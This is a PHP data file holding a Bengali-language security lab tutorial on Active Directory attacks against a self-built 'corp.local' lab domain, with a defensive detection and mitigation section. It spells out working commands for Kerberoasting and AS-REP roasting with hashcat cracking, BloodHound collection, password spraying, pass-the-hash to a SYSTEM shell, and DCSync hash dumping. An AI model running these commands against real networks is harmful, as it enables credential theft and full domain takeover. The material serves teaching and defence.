<?php
return [
    'title'   => 'Cyber Security Lab 14: Active Directory Attacks – Kerberoasting, BloodHound, Pass-the-Hash ও Domain Admin',
    'cat'     => 'security',
    'date'    => '2026-11-11',
    'level'   => 'Advanced',
    'time'    => '80 min lab',
    'image'   => '/images/blog/sec-lab-14-active-directory-attacks.svg',
    'summary' => 'Low-privilege domain user থেকে Domain Admin: AD enumeration, Kerberoasting (SPN → crack), AS-REP roasting, BloodHound দিয়ে attack path, pass-the-hash ও pass-the-ticket (impacket/crackmapexec), এবং detection ও mitigation (LAPS, tiering, strong SPN password)। নিজের lab-এ।',
    'lab'     => <<<'LAB'
@overview
বেশিরভাগ enterprise network **Active Directory**-তে চলে; একটা domain user compromise করে Domain Admin পাওয়া CEH/OSCP/OSEP-এর মূল বিষয়। AD-র নকশাগত বৈশিষ্ট্য (Kerberos, trust) misconfigure করলেই attack path তৈরি হয়।

Attack | কী
Kerberoasting | SPN-যুক্ত service account-এর TGS crack
AS-REP roasting | pre-auth-বিহীন account-এর hash
BloodHound | AD-কে graph করে shortest path to DA
Pass-the-hash | NTLM hash দিয়ে login (password ছাড়া)
Pass-the-ticket | Kerberos ticket পুনর্ব্যবহার

> warn: শুধু নিজের lab-এর AD (Lab 5-এর corp.local)-এ।

@scenario
Lab 5-এর `corp.local`-এ আপনার হাতে একটা low-priv domain user (lowpriv)। লক্ষ্য: enumerate করে একটা path খুঁজে Domain Admin হওয়া।

@objectives
- AD enumeration (ldapsearch, crackmapexec, PowerView)
- Kerberoasting ও crack
- AS-REP roasting
- BloodHound collection ও path
- Pass-the-hash
- DCSync ধারণা
- Detection ও mitigation

@requirements
- Lab 5-এর DC01 + domain user
- Kali: impacket, crackmapexec, BloodHound, Hashcat
- weak service account (Lab 5-এ SPN দেওয়া)

@topology
Kali (domain user) → Kerberoast/BloodHound → pass-the-hash → Domain Admin। (উপরের diagram)

@table
Step | tool | ফল
Enum | crackmapexec, ldapsearch | users, SPN, admins
Kerberoast | impacket GetUserSPNs | TGS hash
Crack | hashcat -m 13100 | service password
BloodHound | SharpHound → BloodHound | path to DA
Pass-the-hash | crackmapexec, psexec.py | admin access

@step AD enumeration
#purpose
Domain-এর user, group, SPN, admin ম্যাপ।
#config
[[term title="Enumerate the domain"]]
$ crackmapexec smb 192.168.56.30 -u lowpriv -p 'Password1' --users
$ crackmapexec smb 192.168.56.30 -u lowpriv -p 'Password1' --groups
$ ldapsearch -x -H ldap://192.168.56.30 -D 'lowpriv@corp.local' -w 'Password1' \
    -b 'dc=corp,dc=local' '(objectClass=user)' sAMAccountName
# SPN-যুক্ত accounts:
$ impacket-GetUserSPNs -dc-ip 192.168.56.30 corp.local/lowpriv:Password1
[[/term]]
#explain
একটা বৈধ domain user দিয়েই (admin নয়) প্রচুর তথ্য পড়া যায় – AD-তে authenticated user-দের read access বেশি। SPN-যুক্ত account = Kerberoast target।
#expected
User, group, SPN তালিকা।

@step Kerberoasting
#purpose
Service account-এর password crack (তারা প্রায়ই দুর্বল ও পুরনো)।
#config
[[term title="Kerberoast"]]
$ impacket-GetUserSPNs -dc-ip 192.168.56.30 corp.local/lowpriv:Password1 -request -outputfile kerb.hash
$ hashcat -m 13100 kerb.hash /usr/share/wordlists/rockyou.txt
# svc_sql : Summer2021!
[[/term]]
#explain
যেকোনো domain user SPN account-এর **TGS ticket** চাইতে পারে; ticket ঐ account-এর password দিয়ে encrypted, তাই offline crack করা যায় (DC-তে কোনো alert ছাড়াই অনেক ক্ষেত্রে)। দুর্বল service password = সহজ জয়।
#expected
Service account-এর password crack।

@step AS-REP roasting
#purpose
"Do not require Kerberos preauth"-যুক্ত account-এর hash (password ছাড়া)।
#config
[[term title="AS-REP roast"]]
$ impacket-GetNPUsers -dc-ip 192.168.56.30 corp.local/ -usersfile users.txt -no-pass
$ hashcat -m 18200 asrep.hash /usr/share/wordlists/rockyou.txt
[[/term]]
#explain
Pre-auth বন্ধ থাকলে কোনো credential ছাড়াই ঐ user-এর AS-REP (crackable) পাওয়া যায়। পুরনো app compatibility-র জন্য প্রায়ই এটা থাকে।
#expected
AS-REP hash (থাকলে)।

@step BloodHound দিয়ে attack path
#purpose
AD-কে graph করে DA-তে সবচেয়ে সহজ path।
#config
[[term title="Collect and analyse"]]
$ bloodhound-python -d corp.local -u lowpriv -p Password1 -ns 192.168.56.30 -c All
# অথবা Windows-এ: SharpHound.exe -c All
# BloodHound GUI-তে zip import → "Shortest Paths to Domain Admins"
[[/term]]
<figure class="lab-fig"><img src="/images/blog/sec/sec-bloodhound.svg" alt="BloodHound shortest path to Domain Admins through a Kerberoastable service account" loading="lazy"><figcaption>BloodHound: lowpriv → helpdesk → svc_sql (Kerberoastable) → SRV-DB01 → Domain Admin।</figcaption></figure>
#explain
BloodHound relationship (MemberOf, GenericAll, AdminTo, HasSession) থেকে path বের করে – যা হাতে খুঁজে পাওয়া প্রায় অসম্ভব। Defender-রাও একই graph দিয়ে ঝুঁকিপূর্ণ edge কাটে।
#expected
DA-তে একটা path।

@step Pass-the-hash ও lateral movement
#purpose
Crack করা password/hash দিয়ে অন্য machine-এ ও উপরে।
#config
[[term title="Use the credentials"]]
$ crackmapexec smb 192.168.56.0/24 -u svc_sql -p 'Summer2021!'       # কোথায় admin?
$ crackmapexec smb 192.168.56.30 -u admin -H <NTLM-hash>             # pass-the-hash
$ impacket-psexec corp.local/admin@192.168.56.30 -hashes :<NTLM>    # SYSTEM shell
# DCSync (Domain Admin হলে):
$ impacket-secretsdump corp.local/da_user:pass@192.168.56.30
[[/term]]
#explain
- **Pass-the-hash**: NTLM hash দিয়েই authenticate (plaintext লাগে না) – Windows-এর নকশাগত দুর্বলতা।
- crackmapexec দিয়ে এক credential কোন কোন host-এ admin তা দ্রুত দেখা যায় (password spray)।
- DA হলে **DCSync** দিয়ে সব hash (krbtgt সহ → Golden Ticket)।
#expected
Admin access, DA পর্যন্ত।

@step Detection ও mitigation (defence)
#purpose
Blue team দৃষ্টিকোণ।
#config
Attack | detect / mitigate
Kerberoast | strong (25+ char) service password, gMSA; Event 4769 anomaly (Lab 17)
AS-REP roast | pre-auth চালু রাখুন
Pass-the-hash | LAPS (unique local admin), no reused admin, Credential Guard
BloodHound path | tiering (tier 0 আলাদা), unnecessary ACL সরান
DCSync | Event 4662 (replication) monitor
#explain
Lab 17-এর SIEM Event 4769 (many TGS), 4625 (brute), 4662 (DCSync) দিয়ে এগুলো ধরে। AD hardening (tiering, LAPS, gMSA) attack path ভেঙে দেয়।
#expected
Detection ও mitigation তালিকা।

@verify
[[term title="Verify"]]
$ crackmapexec smb 192.168.56.30 -u da_user -p 'cracked' 
#  (Pwn3d!)  = Domain Admin
[[/term]]
- Low-priv থেকে Domain Admin হওয়া গেছে।
- কোন path ব্যবহার হলো নথিভুক্ত।
- Detection জানা।

@trouble
Problem | Cause | Fix
GetUserSPNs কিছু নেই | কোনো SPN account নেই | Lab 5-এ SPN দিন
Clock skew error | Kerberos time | `ntpdate DC` / timezone
BloodHound খালি | collection fail | credential/DNS, -ns DC
pass-the-hash fail | SMB signing/Defender | lab-এ off, সঠিক hash
crackmapexec no access | ভুল cred | password/hash যাচাই

@summary
Low-privilege domain user থেকে AD enumeration, Kerberoasting ও AS-REP roasting দিয়ে service account crack, BloodHound দিয়ে path, pass-the-hash দিয়ে lateral movement করে Domain Admin হলাম এবং detection ও mitigation শিখলাম – AD attack-এর মূল, নিজের lab-এ।

@outcomes
- AD enumeration ও attack path বুঝবেন
- Kerberoasting ও roasting করতে পারবেন
- BloodHound ব্যবহার করতে পারবেন
- AD hardening ও detection জানবেন

@practice
1. gMSA/strong password দিয়ে service account বানিয়ে Kerberoast ব্যর্থ করুন।
2. BloodHound-এ একটা edge কেটে path ভাঙুন।
3. Golden Ticket (krbtgt hash) নিয়ে পড়ুন (lab-এ সাবধানে)।

@seo
description: Cyber Security Lab 14 বাংলায়: Active Directory attacks, Kerberoasting, AS-REP roasting, BloodHound, pass-the-hash, DCSync ও mitigation LAPS tiering – CEH OSCP AD hacking নিজের lab-এ।
keywords: active directory attack bangla, kerberoasting, bloodhound, pass the hash, AS-REP roasting, impacket crackmapexec, domain admin, AD security
LAB,
];
